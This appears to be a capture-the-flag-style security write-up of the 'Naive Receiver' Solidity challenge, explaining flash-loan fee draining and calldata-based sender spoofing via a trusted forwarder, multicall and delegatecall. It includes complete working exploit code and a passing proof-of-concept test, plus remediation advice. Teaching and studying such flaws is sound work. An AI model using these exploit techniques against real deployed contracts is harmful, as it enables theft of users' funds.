
# Security Finding: Naive Receiver – Flash Loan Fee Draining and Unauthorized Pool Withdrawal

## 1. Summary

The `NaiveReceiverPool` and `FlashLoanReceiver` contracts contain vulnerabilities that allow an attacker to drain the receiver's funds and subsequently withdraw all funds held by the pool.

The first vulnerability exists because the `FlashLoanReceiver` does not validate the initiator of a flash loan. Although the receiver checks that the callback comes from the legitimate pool, it does not verify who requested the loan.

The pool charges a fixed fee of 1 WETH per flash loan, regardless of the amount borrowed. An attacker can therefore repeatedly request zero-amount flash loans against the receiver, causing it to pay 1 WETH per request.

The second vulnerability exists in the pool's trusted-forwarder and multicall implementation. The pool's custom `_msgSender()` function identifies the sender by reading the last 20 bytes of calldata when a request comes through the trusted forwarder.

By combining a signed forwarder request, `multicall`, and `delegatecall`, an attacker can append the deployer's address to the inner withdrawal calldata. The pool then incorrectly identifies the deployer as the caller and allows the attacker to withdraw the deployer's entire credited balance.

Together, these vulnerabilities allow an attacker to transfer the receiver's 10 WETH and the pool's 1,000 WETH to the recovery address.

## 2. Severity

**Critical: Unauthorized Withdrawal of Pool Funds**

The vulnerabilities can be exploited by an unprivileged attacker without obtaining the deployer's private key.

The first vulnerability allows the attacker to drain the receiver's WETH balance through repeated flash-loan fees.

The second vulnerability allows the attacker to bypass the pool's intended sender identification and withdraw the deployer's credited balance.

The combined impact is the loss of all 1,010 WETH held by the pool and receiver.

## 3. Affected Contracts

**Contracts:**
- `FlashLoanReceiver.sol`
- `NaiveReceiverPool.sol`
- `BasicForwarder.sol`
- `Multicall.sol`

**Affected functionality:**
- `FlashLoanReceiver.onFlashLoan()`
- `NaiveReceiverPool.flashLoan()`
- `NaiveReceiverPool._msgSender()`
- `NaiveReceiverPool.withdraw()`
- `Multicall.multicall()`
- `BasicForwarder.execute()`

### Vulnerable code: FlashLoanReceiver

The receiver's callback approves the pool to collect the loan amount plus the fee:

```solidity
function onFlashLoan(
    address initiator,
    address token,
    uint256 amount,
    uint256 fee,
    bytes calldata
) external returns (bytes32) {
    if (msg.sender != address(pool)) {
        revert UnexpectedFlashLoan();
    }

    if (token != address(pool.weth())) {
        revert UnexpectedToken();
    }

    uint256 amountWithFee = amount + fee;

    weth.approve(address(pool), amountWithFee);

    return CALLBACK_SUCCESS;
}
```

The callback checks the caller and token, but does not validate `initiator`.

### Vulnerable code: NaiveReceiverPool

The pool charges a fixed fee:

```solidity
uint256 private constant FIXED_FEE = 1e18;
```

Its flash-loan function uses this fixed fee when calling the receiver:

```solidity
receiver.onFlashLoan(
    msg.sender,
    address(weth),
    amount,
    FIXED_FEE,
    data
);
```

This means even a 0 amount flash loan costs the receiver 1 WETH.

### Vulnerable code: Custom sender identification

The pool overrides `_msgSender()`:

```solidity
function _msgSender()
    internal
    view
    override
    returns (address)
{
    if (
        msg.sender == trustedForwarder &&
        msg.data.length >= 20
    ) {
        return address(
            bytes20(msg.data[msg.data.length - 20:])
        );
    } else {
        return super._msgSender();
    }
}
```

When a call comes from the trusted forwarder, the function assumes that the last 20 bytes of calldata represent the actual sender.

This assumption becomes unsafe when combined with multicall and delegatecall.

## 4. Root Cause Analysis

There are two separate root causes.

### 4.1 Missing initiator validation

The receiver validates that the flash-loan callback comes from the pool, but it does not validate the `initiator` parameter.
In an ERC-3156 flash loan, the initiator identifies the address that requested the loan.
Because this value is ignored, any address can trigger a flash loan against the receiver.

The pool also uses a fixed fee of 1 WETH, independent of the borrowed amount.
Consequently, requesting a zero-amount flash loan still causes the receiver to pay 1 WETH.

### 4.2 Incorrect sender identification through calldata

The pool uses a trusted forwarder to support meta-transactions.
However, its custom `_msgSender()` implementation relies on the last 20 bytes of calldata to identify the actual sender.

The `Multicall` implementation uses `delegatecall` to execute individual calls.
Unlike a normal external call, `delegatecall` preserves the original `msg.sender` and executes the function in the context of the calling contract.

When the forwarder calls `multicall`, the inner withdrawal function executes with the forwarder as `msg.sender`.
The pool's `_msgSender()` function then reads the last 20 bytes of the inner withdrawal calldata.

An attacker can deliberately append the deployer's address to those bytes, causing the pool to incorrectly identify the deployer as the sender. The forwarder still verifies the player's signature correctly. The vulnerability is in how the pool interprets the sender after the forwarded request enters the multicall execution path.

## 5. Attack Scenario

The exploit consists of two main stages.

### Step 1: Trigger zero-amount flash loans

The attacker deploys an attack contract that calls the pool's `flashLoan()` function ten times.

```solidity
function attack(address victim) external {
    address token = address(pool.weth());

    for (uint256 i = 0; i < 10; i++) {
        pool.flashLoan(
            IERC3156FlashBorrower(victim),
            token,
            0,
            ""
        );
    }
}
```

Each flash loan requests zero WETH but charges the receiver a fixed fee of 1 WETH.

### Step 2: Drain the receiver's balance

For each flash loan:

1. The pool calls the receiver's `onFlashLoan()` function.
2. The receiver approves the pool to collect 1 WETH.
3. The pool transfers 1 WETH from the receiver to itself.
4. The process repeats.

After ten flash loans, the receiver loses all 10 WETH.
The pool collects 10 WETH in fees.

### Step 3: Construct a malicious withdrawal call

After collecting the fees, the deployer's credited balance becomes 1,010 WETH.
The attacker constructs a normal withdrawal call and appends the deployer's address to its calldata:

```solidity
bytes memory withdrawCall = abi.encodePacked(
    abi.encodeCall(
        pool.withdraw,
        (
            WETH_IN_POOL + WETH_IN_RECEIVER,
            payable(recovery)
        )
    ),
    bytes20(deployer)
);
```

The appended address is intended to be interpreted as the sender by the pool's custom `_msgSender()` function.

### Step 4: Place the withdrawal inside multicall

The malicious withdrawal call is placed inside a multicall:

```solidity
bytes[] memory calls = new bytes[](1);

calls[0] = withdrawCall;
```

The attacker then creates a forwarder request targeting the pool:

```solidity
BasicForwarder.Request memory request =
    BasicForwarder.Request({
        from: player,
        target: address(pool),
        value: 0,
        gas: 1_000_000,
        nonce: forwarder.nonces(player),
        data: abi.encodeCall(pool.multicall, (calls)),
        deadline: block.timestamp + 1 days
    });
```

### Step 5: Sign the forwarder request
The attacker signs the request using the player's private key:

```solidity
bytes32 digest = keccak256(
    abi.encodePacked(
        "\x19\x01",
        forwarder.domainSeparator(),
        forwarder.getDataHash(request)
    )
);

(uint8 v, bytes32 r, bytes32 s) =
    vm.sign(playerPk, digest);

bytes memory signature =
    abi.encodePacked(r, s, v);
```

This is a valid signature from the player. The attacker does not need the deployer's private key.

### Step 6: Execute the request

The attacker submits the signed request:

```solidity
forwarder.execute(request, signature);
```

The forwarder verifies the signature and executes the multicall.
The multicall uses `delegatecall` to execute the withdrawal.

Because the original caller is the trusted forwarder, the pool's custom `_msgSender()` function reads the final 20 bytes of the inner withdrawal calldata.

Those bytes contain the deployer's address.
The pool therefore treats the withdrawal as if it were initiated by the deployer.

### Step 7: Withdraw all pool funds

The withdrawal transfers 1,010 WETH to the recovery address.
The resulting balances are:

| Account | Initial balance | Final balance |
|---|---:|---:|
| Pool | 1,000 WETH | 0 WETH |
| Receiver | 10 WETH | 0 WETH |
| Recovery | 0 WETH | 1,010 WETH |

## 6. Impact

The combined vulnerabilities allow an unprivileged attacker to drain all WETH held by the receiver and pool.
The consequences include:

- The receiver loses its entire 10 WETH balance.
- The pool's 1,000 WETH balance is withdrawn.
- The deployer's credited deposit balance is withdrawn without authorization.
- The attacker does not need the deployer's private key.
- The attack uses a valid player-signed forwarder request rather than bypassing signature verification.

The primary impact is the unauthorized withdrawal of all funds held by the affected contracts.

## 7. Proof of Concept

The following test demonstrates the complete exploit:

```solidity
function test_naiveReceiver() public checkSolvedByPlayer {
    // STEP 1: Drain the receiver through zero-value flash loans
    attacker.attack(address(receiver));

    // STEP 2: Construct the malicious multicall payload
    bytes[] memory calls = new bytes[](1);

    bytes memory withdrawCall = abi.encodePacked(
        abi.encodeCall(
            pool.withdraw,
            (
                WETH_IN_POOL + WETH_IN_RECEIVER,
                payable(recovery)
            )
        ),
        bytes20(deployer)
    );

    calls[0] = withdrawCall;

    // STEP 3: Construct the forwarder request
    BasicForwarder.Request memory request =
        BasicForwarder.Request({
            from: player,
            target: address(pool),
            value: 0,
            gas: 1_000_000,
            nonce: forwarder.nonces(player),
            data: abi.encodeCall(pool.multicall, (calls)),
            deadline: block.timestamp + 1 days
        });

    // STEP 4: Sign the request using the player's private key
    bytes32 digest = keccak256(
        abi.encodePacked(
            "\x19\x01",
            forwarder.domainSeparator(),
            forwarder.getDataHash(request)
        )
    );

    (uint8 v, bytes32 r, bytes32 s) =
        vm.sign(playerPk, digest);

    bytes memory signature =
        abi.encodePacked(r, s, v);

    // STEP 5: Execute the signed request
    forwarder.execute(request, signature);
}
```

The challenge's `_isSolved()` function verifies that:

```solidity
assertEq(
    weth.balanceOf(address(receiver)),
    0,
    "Unexpected balance in receiver contract"
);

assertEq(
    weth.balanceOf(address(pool)),
    0,
    "Pool is not empty"
);

assertEq(
    weth.balanceOf(recovery),
    WETH_IN_POOL + WETH_IN_RECEIVER,
    "Not enough WETH in recovery account"
);
```

The test passes successfully:

```text
[PASS] test_naiveReceiver()

Suite result: ok. 1 passed; 0 failed; 0 skipped
```

The final recovery balance is 1,010 WETH.

## 8. Recommended Remediation

Both vulnerabilities should be addressed independently.

### Option 1: Validate the flash-loan initiator

The receiver should verify that the initiator is authorized to request flash loans.

For example:

```solidity
if (initiator != address(this)) {
    revert UnauthorizedInitiator();
}
```

The exact authorization policy should reflect the intended use of the receiver.

Alternatively, the receiver could explicitly authorize approved callers.

### Option 2: Improve sender handling in the trusted forwarder

The pool should not blindly trust the last 20 bytes of arbitrary calldata to identify the sender.
The forwarder and recipient should use a clearly defined, consistent mechanism for handling forwarded requests.
Sender information should be validated and extracted only from a trusted and unambiguous context.

## 9. Conclusion

The Naive Receiver challenge demonstrates how multiple seemingly small security mistakes can combine into a critical exploit.

The first vulnerability allows anyone to drain a receiver's balance by repeatedly triggering flash loans with a fixed fee.

The second vulnerability allows an attacker to manipulate sender identification through the interaction between a trusted forwarder, multicall, and delegatecall.

Although the forwarder correctly verifies the player's signature, the pool incorrectly interprets the sender of the inner withdrawal call.

Together, these vulnerabilities allow an attacker to drain the receiver and withdraw the entire pool balance.

**Key Security Lessons:**

- Flash-loan receivers should validate the initiator, not just the callback caller.
- Fixed fees must be considered when evaluating zero-amount flash loans.
- Trusted forwarders must handle sender identification securely.
- `delegatecall` preserves the original `msg.sender`, which can create unexpected authorization behavior.
- Calldata should never be treated as trustworthy proof of identity without proper validation.
- Combining multicall and meta-transactions requires careful security review.
